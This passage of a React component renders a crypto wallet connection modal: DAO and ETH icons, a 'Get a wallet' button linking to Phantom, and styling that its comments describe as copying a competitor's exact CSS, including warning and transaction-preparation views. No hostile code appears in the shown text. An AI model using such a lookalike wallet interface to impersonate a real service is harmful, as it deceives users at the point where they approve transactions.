                          <path d="M0.5 24.9C0.5 20.2652 0.50047 16.8221 0.744315 14.105C0.987552 11.3946 1.46987 9.45504 2.40484 7.81585C3.69145 5.56019 5.56019 3.69145 7.81585 2.40484C9.45504 1.46987 11.3946 0.987552 14.105 0.744315C16.8221 0.50047 20.2652 0.5 24.9 0.5H35.1C39.7348 0.5 43.1779 0.50047 45.895 0.744315C48.6054 0.987552 50.545 1.46987 52.1841 2.40484C54.4398 3.69145 56.3086 5.56019 57.5952 7.81585C58.5301 9.45504 59.0124 11.3946 59.2557 14.105C59.4995 16.8221 59.5 20.2652 59.5 24.9V35.1C59.5 39.7348 59.4995 43.1779 59.2557 45.895C59.0124 48.6054 58.5301 50.545 57.5952 52.1841C56.3086 54.4398 54.4398 56.3086 52.1841 57.5952C50.545 58.5301 48.6054 59.0124 45.895 59.2557C43.1779 59.4995 39.7348 59.5 35.1 59.5H24.9C20.2652 59.5 16.8221 59.4995 14.105 59.2557C11.3946 59.0124 9.45504 58.5301 7.81585 57.5952C5.56019 56.3086 3.69145 54.4398 2.40484 52.1841C1.46987 50.545 0.987552 48.6054 0.744315 45.895C0.50047 43.1779 0.5 39.7348 0.5 35.1V24.9Z" stroke="#062B2B" strokeOpacity="0.1"/>
                          <path d="M19 52C24.5228 52 29 47.5228 29 42C29 36.4772 24.5228 32 19 32C13.4772 32 9 36.4772 9 42C9 47.5228 13.4772 52 19 52Z" fill="#FF974C" stroke="white" strokeWidth="2"/>
                          <path fillRule="evenodd" clipRule="evenodd" d="M42.8437 8.3264C42.4507 7.70891 41.5493 7.70891 41.1564 8.32641L28.978 27.4638C28.5544 28.1295 29.0326 29.0007 29.8217 29.0007H54.1783C54.9674 29.0007 55.4456 28.1295 55.022 27.4638L42.8437 8.3264Z" fill="white"/>
                          <path fillRule="evenodd" clipRule="evenodd" d="M42.3348 11.6456C42.659 11.7608 42.9061 12.1492 43.4005 12.926L50.7332 24.4488C51.2952 25.332 51.5763 25.7737 51.5254 26.1382C51.4915 26.3808 51.3698 26.6026 51.1833 26.7614C50.9031 27 50.3796 27 49.3327 27H34.6673C33.6204 27 33.0969 27 32.8167 26.7614C32.6302 26.6026 32.5085 26.3808 32.4746 26.1382C32.4237 25.7737 32.7048 25.332 33.2669 24.4488L40.5995 12.926C41.0939 12.1492 41.341 11.7608 41.6652 11.6456C41.8818 11.5687 42.1182 11.5687 42.3348 11.6456ZM35.0001 26.999C38.8661 26.999 42.0001 23.865 42.0001 19.999C42.0001 23.865 45.1341 26.999 49.0001 26.999H35.0001Z" fill="#FF974C"/>
                          <path d="M10.1061 9.35712C9.9973 9.67775 9.99867 10.0388 9.99978 10.3323C9.99989 10.3611 10 10.3893 10 10.4167V25.5833C10 25.6107 9.99989 25.6389 9.99978 25.6677C9.99867 25.9612 9.9973 26.3222 10.1061 26.6429C10.306 27.2317 10.7683 27.694 11.3571 27.8939C11.6777 28.0027 12.0388 28.0013 12.3323 28.0002C12.3611 28.0001 12.3893 28 12.4167 28H19C24.5228 28 29 23.5228 29 18C29 12.4772 24.5228 8 19 8H12.4167C12.3893 8 12.3611 7.99989 12.3323 7.99978C12.0388 7.99867 11.6778 7.9973 11.3571 8.10614C10.7683 8.306 10.306 8.76834 10.1061 9.35712Z" fill="#FF974C" stroke="white" strokeWidth="2"/>
                          <circle cx="19" cy="18" r="4" fill="#EB8B47" stroke="white" strokeWidth="2"/>
                          <circle cx="19" cy="42" r="4" fill="#EB8B47" stroke="white" strokeWidth="2"/>
                        </g>
                        <defs><clipPath id="dao-a"><rect width="60" height="60" fill="white"/></clipPath></defs>
                      </svg>
                    </div>
                    {/* eth icon */}
                    <div style={{ width: '40px', height: '40px', borderRadius: APPKIT.borderRadius['4xs'], overflow: 'hidden' }}>
                      <svg width="40" height="40" fill="none" viewBox="0 0 60 60">
                        <g clipPath="url(#eth-a)">
                          <rect width="60" height="60" fill="#987DE8" rx="30"/>
                          <path fill="#fff" fillRule="evenodd" d="m15.48 28.37 11.97-19.3a3 3 0 0 1 5.1 0l11.97 19.3a6 6 0 0 1 .9 3.14v.03a6 6 0 0 1-1.16 3.56L33.23 50.2a4 4 0 0 1-6.46 0L15.73 35.1a6 6 0 0 1-1.15-3.54v-.03a6 6 0 0 1 .9-3.16Z" clipRule="evenodd"/>
                          <path fill="#643CDD" d="M30.84 10.11a1 1 0 0 0-.84-.46V24.5l12.6 5.53a2 2 0 0 0-.28-1.4L30.84 10.11Z"/>
                          <path fill="#BDADEB" d="M30 9.65a1 1 0 0 0-.85.46L17.66 28.64a2 2 0 0 0-.26 1.39L30 24.5V9.65Z"/>
                          <path fill="#643CDD" d="M30 50.54a1 1 0 0 0 .8-.4l11.24-15.38c.3-.44-.2-1-.66-.73l-9.89 5.68a3 3 0 0 1-1.5.4v10.43Z"/>
                          <path fill="#BDADEB" d="m17.97 34.76 11.22 15.37c.2.28.5.41.8.41V40.11a3 3 0 0 1-1.49-.4l-9.88-5.68c-.47-.27-.97.3-.65.73Z"/>
                          <path fill="#401AB3" d="M42.6 30.03 30 24.5v13.14a3 3 0 0 0 1.5-.4l10.14-5.83a2 2 0 0 0 .95-1.38Z"/>
                          <path fill="#7C5AE2" d="M30 37.64V24.46l-12.6 5.57a2 2 0 0 0 .97 1.39l10.13 5.82a3 3 0 0 0 1.5.4Z"/>
                        </g>
                        <rect width="59" height="59" x=".5" y=".5" stroke="#fff" strokeOpacity=".1" rx="29.5"/>
                        <defs><clipPath id="eth-a"><rect width="60" height="60" fill="#fff" rx="30"/></clipPath></defs>
                      </svg>
                    </div>
                  </div>
                  <h3 style={{ color: APPKIT.colors.fg100, fontSize: APPKIT.typography.paragraph, fontWeight: '600', marginBottom: APPKIT.spacing.xs }}>Your gateway to a new web</h3>
                  <p style={{ color: APPKIT.colors.fg200, fontSize: APPKIT.typography.small, lineHeight: '1.4' }}>With your wallet, you can explore and interact with DeFi, NFTs, DAOs, and much more.</p>
                </div>

                {/* Get a wallet button */}
                <button
                  onClick={() => window.open('https://phantom.app/', '_blank')}
                  style={{
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center',
                    gap: APPKIT.spacing.xs,
                    padding: `${APPKIT.spacing.s} ${APPKIT.spacing.xxl}`,
                    borderRadius: '999px',
                    backgroundColor: APPKIT.colors.accent100,
                    color: '#ffffff',
                    fontSize: APPKIT.typography.small,
                    fontWeight: '600',
                    cursor: 'pointer',
                    border: 'none',
                    transition: 'background-color 200ms ease',
                  }}
                  onMouseEnter={(e) => e.currentTarget.style.backgroundColor = 'hsla(231, 100%, 65%, 1)'}
                  onMouseLeave={(e) => e.currentTarget.style.backgroundColor = APPKIT.colors.accent100}
                >
                  <svg width="16" height="16" viewBox="0 0 24 24" fill="none">
                    <rect x="2" y="6" width="20" height="14" rx="2" stroke="white" strokeWidth="2"/>
                    <path d="M2 10h20" stroke="white" strokeWidth="2"/>
                  </svg>
                  Get a wallet
                </button>
              </div>
            )}
          </div>
        </div>
      </div>

      {/* AppKit Custom Styles */}
      <style>{`
        @font-face {
          font-family: 'KHTeka';
          src: url('https://fonts.reown.com/KHTeka-Regular.woff2') format('woff2');
          font-weight: 400;
          font-style: normal;
          font-display: swap;
        }
        @font-face {
          font-family: 'KHTeka';
          src: url('https://fonts.reown.com/KHTeka-Medium.woff2') format('woff2');
          font-weight: 500;
          font-style: normal;
          font-display: swap;
        }
        @font-face {
          font-family: 'KHTeka';
          src: url('https://fonts.reown.com/KHTeka-Medium.woff2') format('woff2');
          font-weight: 600;
          font-style: normal;
          font-display: swap;
        }
        @font-face {
          font-family: 'KHTeka';
          src: url('https://fonts.reown.com/KHTeka-Medium.woff2') format('woff2');
          font-weight: 700;
          font-style: normal;
          font-display: swap;
        }
        .overflow-y-auto::-webkit-scrollbar,
        .hide-scrollbar::-webkit-scrollbar {
          display: none;
        }
        input::placeholder {
          color: ${APPKIT.colors.fg275} !important;
        }
        @keyframes appkit-zoom-in {
          0% { transform: scale(0.95) translateY(0); }
          100% { transform: scale(1) translateY(0); }
        }
        @keyframes appkit-loading-dash {
          to { stroke-dashoffset: 0px; }
        }
        .appkit-loading-dash {
          animation: appkit-loading-dash 1s linear infinite;
        }
        @keyframes appkit-shake {
          0% { transform: translateX(0); }
          25% { transform: translateX(3px); }
          50% { transform: translateX(-3px); }
          75% { transform: translateX(3px); }
          100% { transform: translateX(0); }
        }

        /* ─── Warning view: shimmer animation ─── */
        @keyframes appkit-shimmer {
          from { background-position: -250% 0; }
          to { background-position: 250% 0; }
        }
        .appkit-warning-shimmer {
          background: linear-gradient(120deg, #1a1a1a 5%, #1a1a1a 48%, #222 55%, #222 60%, #222 calc(60% + 10px), #1a1a1a calc(60% + 12px), #1a1a1a 100%);
          background-size: 250%;
          animation: appkit-shimmer 3s linear infinite reverse;
        }
        .appkit-warning-video.loaded {
          border: 1px solid ${APPKIT.colors.grayGlass010};
          box-shadow: 0px 14px 64px -4px rgba(0, 0, 0, 0.15), 0px 8px 22px -6px rgba(0, 0, 0, 0.15);
        }

        /* ─── Warning view: responsive video sizing (competitor's exact breakpoints) ─── */
        @media (max-height: 700px) {
          .appkit-warning-video { width: 226px !important; height: 342px !important; }
        }
        @media (max-height: 650px) {
          .appkit-warning-video { width: 202px !important; height: 306px !important; }
        }
        @media (max-height: 620px) {
          .appkit-warning-video { width: 179px !important; height: 270px !important; }
        }
        @media (max-height: 590px) {
          .appkit-warning-video { width: 155px !important; height: 234px !important; }
        }

        /* ─── tx-prepare view: progress bar animation (competitor's exact CSS) ─── */
        @keyframes appkit-progress-load {
          0% { width: 0; }
          100% { width: 100%; }
        }
        .appkit-progress-value {
          animation: appkit-progress-load 4s normal forwards !important;
        }

        /* ─── Mobile bottom-sheet (competitor exact: 468px breakpoint) ─── */
        .appkit-modal-flex {
          padding: 16px;
        }
        @keyframes appkit-slide-in {
          0% { transform: scale(1) translateY(50px); }
          100% { transform: scale(1) translateY(0); }
        }
        @media (max-width: 468px) {
          .appkit-modal-flex {
            align-items: flex-end !important;
            justify-content: center !important;
            padding: 0 !important;
          }
          .appkit-card {
            max-width: 100% !important;
            border-bottom-left-radius: 0px !important;
            border-bottom-right-radius: 0px !important;
            animation: appkit-slide-in 0.2s var(--wui-ease, cubic-bezier(0.25, 0.1, 0.25, 1)) !important;
            animation-fill-mode: backwards !important;
            padding-bottom: env(safe-area-inset-bottom, 0px);
          }
        }
      `}</style>
    </>
  );
}
